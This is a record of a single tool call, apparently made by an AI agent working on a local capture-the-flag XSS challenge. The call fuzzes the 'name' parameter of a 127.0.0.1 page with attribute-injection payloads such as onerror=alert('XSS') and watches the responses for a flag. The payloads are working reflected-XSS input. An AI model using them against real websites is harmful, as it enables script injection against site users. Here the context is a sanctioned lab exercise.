# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量对比不同 name 形态的响应，探测服务端成功判定与 flag 出现条件","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-body-size":1500,"max-requests":10,"query":{"name":"{{params(p)}}"},"regexp-match":"(?i)flag\\{|congrat|solved|success|good luck","timeout":10,"url":"http://127.0.0.1:33076/page","variables":{"p":["","XSS","alert\u0026apos;XSS\u0026apos;","x\" onerror=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41; x=\"","x\" onload=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41; x=\"","x\" onerror=alert\u0026#40;1\u0026#41; x=\"","x\" onerror=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41;"]}},"identifier":"success_oracle_probe"}
```

